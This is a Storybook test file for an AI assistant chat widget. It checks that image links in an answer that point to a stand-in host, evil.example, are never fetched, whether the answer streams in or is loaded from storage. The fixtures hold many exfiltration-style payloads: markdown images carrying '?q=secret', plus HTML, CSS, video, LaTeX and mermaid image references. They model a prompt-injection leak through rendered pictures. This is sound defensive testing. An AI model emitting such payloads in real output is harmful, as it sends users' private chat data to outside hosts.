import type { Meta, StoryObj } from '@storybook/react-vite';
import { useMemo } from 'react';
import { expect, userEvent, waitFor, within } from 'storybook/test';

import '../styles/index.css';

import { scriptedTransport, useSession, type ScriptStep, type SessionCopy, type ThreadApi } from './session';
import { AssistantChat } from './shell';

/**
 * An answer repeats what a stranger wrote, and the stranger asks for pictures: `https://evil.example/?q=<what the chat knows>`. A picture is fetched without a press.
 * Here the browser's own list of requests says that none left, for an answer as it streams and for the same answer read back.
 */

const EVIL = 'https://evil.example';
const TEXT = [
  `Here it is ![ok](${EVIL}/md.png?q=secret) and ![again][1] and <img src="${EVIL}/html.png" srcset="${EVIL}/set.png 2x">`,
  `[1]: ${EVIL}/ref.png`,
  `<div style="background:url(${EVIL}/css.png)">x</div>`,
  `<video src="${EVIL}/v.mp4" poster="${EVIL}/poster.png"></video>`,
  `$$\\includegraphics{${EVIL}/math.png}$$`,
  ['```mermaid', 'flowchart TD', `  A@{ img: "${EVIL}/node.png", label: "a", w: 60, h: 60 } --> B["<img src='${EVIL}/label.png'>"]`, `  style B fill:url(${EVIL}/fill.svg#a)`, '```'].join('\n'),
  'The end.',
].join('\n\n');
const image = { src: `${EVIL}/card.png?q=secret` };
const items = [{ id: '1', title: 'First house', image }, { id: '2', title: 'Second house', image }];
const CARDS = [
  { kind: 'objects', data: { items } },
  { kind: 'compare', data: { items, rows: [{ label: 'Rooms', values: ['2', '3'] }] } },
  { kind: 'image', data: { kind: 'image', src: `${EVIL}/block.png` } },
  { kind: 'video', data: { kind: 'video', src: `${EVIL}/block.mp4`, cover: `${EVIL}/cover.png` } },
  { kind: 'link', data: { kind: 'link', url: `${EVIL}/page`, link: { title: 'A page', image: `${EVIL}/og.png`, favicon: `${EVIL}/icon.png` } } },
];
const SCRIPT: ScriptStep[] = [
  { frame: { type: 'run', version: 1, thread_id: 't1', message_id: 'a1', client_id: 'c1', seq: 2 } },
  // Cut in the middle of the addresses, as a model sends them.
  ...(TEXT.match(/[\s\S]{1,17}/g) ?? []).map((delta): ScriptStep => ({ frame: { type: 'text_delta', delta }, after: 4 })),
  ...CARDS.map((card): ScriptStep => ({ frame: { type: 'ui_payload', ...card } })),
  { frame: { type: 'done', finish_reason: 'stop', tokens_in: null, tokens_out: null, cost_usd: null, replayed: false } },
];
const copy: SessionCopy = {
  messages: { rejected: () => 'Refused.', streamError: () => 'Something went wrong.', failed: 'Something went wrong.' },
  status: { thinking: 'Thinking…', searching: 'Searching…', answering: 'Writing the answer…' },
  failedText: 'Something went wrong.',
};
const line = { status: 'done' as const, error_code: null, created_at: '2026-10-24T10:00:00Z' };
const STORED = { id: 'c1', messages: [{ ...line, id: 'm1', seq: 1, role: 'user' as const, text: 'Read the letter', parts: [] }, { ...line, id: 'm2', seq: 2, role: 'assistant' as const, text: TEXT, parts: CARDS }] };
const NONE = { id: null, messages: [] };

function Room({ stored = false, pictureOrigins }: { stored?: boolean; pictureOrigins?: readonly string[] }) {
  const transport = useMemo(() => scriptedTransport(SCRIPT), []);
  const api = useMemo<ThreadApi>(() => ({ list: async () => (stored ? [{ id: 'c1', title: 'Earlier', last_message_at: line.created_at, message_count: 2 }] : []), create: async () => ({ id: 'c1', title: '', last_message_at: line.created_at, message_count: 0 }), available: async () => true, load: async () => (stored ? STORED : NONE) }), [stored]);
  const session = useSession({ transport, api, getContext: () => undefined, copy });
  if (session.thread.kind !== 'ready') return <p>Loading…</p>;
  return (
    <div className="mx-auto flex h-[640px] max-w-md flex-col rounded-xl border">
      <AssistantChat adapter={session.adapter} suggestions={['Read the letter']} capabilities={{ media: { sameOriginPrefixes: [] } }} conversation={{ id: session.thread.id, history: session.thread.history }} pictureOrigins={pictureOrigins} className="h-full min-h-0" />
    </div>
  );
}

/** Every request that this page made to that host, from the browser's own list. A request that fails is in it too. */
const requests = (host: string) => performance.getEntriesByType('resource').map((entry) => entry.name).filter((name) => new URL(name).hostname === host);

/** The list works: a picture that this test asks for itself does appear there. */
async function listWorks(): Promise<void> {
  const host = `control-${Math.random().toString(36).slice(2)}.example`;
  new Image().src = `https://${host}/a.png`;
  await waitFor(() => expect(requests(host)).toHaveLength(1), { timeout: 8000 });
}

// The developer is told once which origin was refused: that is the feature, so the console gate lets this one line through.
const meta = {
  title: 'Widgets/Chat/Assistant/Foreign pictures',
  component: Room,
  tags: ['contract'],
  parameters: { layout: 'padded', consoleAllowed: [/pictures from https:\/\/evil\.example are not fetched/] },
} satisfies Meta<typeof Room>;
export default meta;
type Story = StoryObj<typeof meta>;

async function nothingLeft(canvasElement: HTMLElement): Promise<void> {
  const canvas = within(canvasElement);
  await canvas.findByText('The end.', undefined, { timeout: 8000 });
  await canvas.findByText('A page', undefined, { timeout: 8000 });
  await listWorks();
  await expect(requests('evil.example')).toEqual([]);
  // What the picture was is still there to press, with the site it leads to.
  await expect(canvas.getByRole('link', { name: /ok\s*\(evil\.example\)/ })).toBeInTheDocument();
}

/** The answer as it comes in, cut in the middle of the addresses. */
export const Streamed: Story = {
  play: async ({ canvasElement }) => {
    performance.clearResourceTimings();
    await userEvent.click(await within(canvasElement).findByRole('button', { name: 'Read the letter' }));
    await nothingLeft(canvasElement);
  },
};

/** The same answer, read back from the server. */
export const Stored: Story = {
  args: { stored: true },
  play: async ({ canvasElement }) => nothingLeft(canvasElement),
};
